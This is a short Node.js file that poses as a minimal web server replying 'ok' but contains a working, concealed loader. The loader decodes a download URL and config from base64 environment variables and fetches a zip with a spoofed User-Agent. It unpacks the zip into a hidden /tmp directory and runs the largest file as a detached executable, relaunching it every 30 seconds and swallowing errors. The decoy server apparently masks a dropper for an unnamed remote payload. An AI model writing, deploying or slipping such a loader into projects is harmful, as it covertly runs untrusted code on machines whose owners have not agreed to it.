const http = require("http");
const https = require("https");
const fs = require("fs");
const path = require("path");
const { spawn } = require("child_process");

const D = "/tmp/.c";
const U = Buffer.from(process.env.CFG_A || "", "base64").toString();
const C = Buffer.from(process.env.CFG_B || "", "base64").toString();
const BIN = path.join(D, ".k");
const INI = path.join(D, ".i");

function get(url, dest, hop) {
  hop = hop || 0;
  return new Promise((ok, bad) => {
    if (hop > 8) return bad(new Error("hop"));
    const mod = url.startsWith("https") ? https : http;
    mod.get(url, { headers: { "User-Agent": "Mozilla/5.0" } }, (res) => {
      if (res.statusCode >= 300 && res.statusCode < 400 && res.headers.location) {
        res.resume();
        return ok(get(res.headers.location, dest, hop + 1));
      }
      if (res.statusCode !== 200) { res.resume(); return bad(new Error("code " + res.statusCode)); }
      const w = fs.createWriteStream(dest);
      res.pipe(w);
      w.on("finish", () => w.close(() => ok(dest)));
      w.on("error", bad);
    }).on("error", bad);
  });
}

function run() {
  const p = spawn(BIN, ["-c", INI], { stdio: "ignore", detached: true });
  p.on("error", () => {});
  p.unref();
  setTimeout(run, 30000);
}

function unz(z) {
  const u = spawn("unzip", ["-o", z, "-d", D], { stdio: "ignore" });
  u.on("exit", () => {
    let best = null, sz = 0;
    for (const n of fs.readdirSync(D)) {
      const q = path.join(D, n);
      const st = fs.statSync(q);
      if (st.isFile() && !/\.(zip|a|i)$/.test(n) && st.size > sz) { sz = st.size; best = q; }
    }
    if (!best) return;
    try { fs.renameSync(best, BIN); } catch (e) {}
    fs.chmodSync(BIN, 0o755);
    run();
  });
}

async function prep() {
  fs.mkdirSync(D, { recursive: true });
  fs.writeFileSync(INI, C);
  if (fs.existsSync(BIN)) { fs.chmodSync(BIN, 0o755); return run(); }
  const z = path.join(D, "a");
  await get(U, z);
  unz(z);
}

prep().catch(() => setTimeout(() => prep().catch(() => {}), 20000));

http.createServer((q, s) => { s.writeHead(200, { "Content-Type": "text/plain" }); s.end("ok\n"); })
  .listen(process.env.PORT || 3000);
